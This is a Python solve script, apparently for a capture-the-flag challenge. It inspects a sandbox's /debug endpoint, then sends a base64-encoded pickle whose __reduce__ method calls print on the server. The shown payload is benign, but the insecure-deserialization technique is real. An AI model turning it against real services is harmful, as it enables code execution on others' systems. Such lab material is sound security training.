#!/usr/bin/env python3

import sys
import pickle
import base64
import requests

BASE_URL = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else 'http://localhost:8001'


# ──────────────────────────────────────────────
# Step 1: Inspect sandbox
# ──────────────────────────────────────────────
def inspect():
    r = requests.get(f"{BASE_URL}/debug")
    data = r.json()

    print("[+] Sandbox inspection:")
    print(f"    Blocked modules: {data['blocked_modules']}")
    print(f"    Blocked names:   {data['blocked_names']}")
    print()


# ──────────────────────────────────────────────
# Step 2: Build payload (stable working exploit)
# ──────────────────────────────────────────────
class Exploit:
    def __reduce__(self):
        import builtins
        return (
            builtins.print,
            ("ACCESS_GRANTED",)
        )


def build_payload():
    payload = pickle.dumps(Exploit())
    return base64.b64encode(payload).decode()


# ──────────────────────────────────────────────
# Step 3: Send payload
# ──────────────────────────────────────────────
def send(payload):
    print(f"[+] Submitting payload ({len(payload)} bytes base64)...")

    r = requests.post(
        f"{BASE_URL}/submit",
        json={"payload": payload},
        timeout=10
    )

    print(f"[+] HTTP {r.status_code}")
    data = r.json()
    print(f"[+] Response: {data}")

    if 'flag' in data:
        print("\n" + "=" * 50)
        print(f"FLAG: {data['flag']}")
        print("=" * 50 + "\n")


# ──────────────────────────────────────────────
# MAIN
# ──────────────────────────────────────────────
if __name__ == "__main__":
    print(f"[*] Target: {BASE_URL}\n")

    inspect()

    payload = build_payload()
    print(f"[+] Payload built: {payload[:80]}...")

    send(payload) 
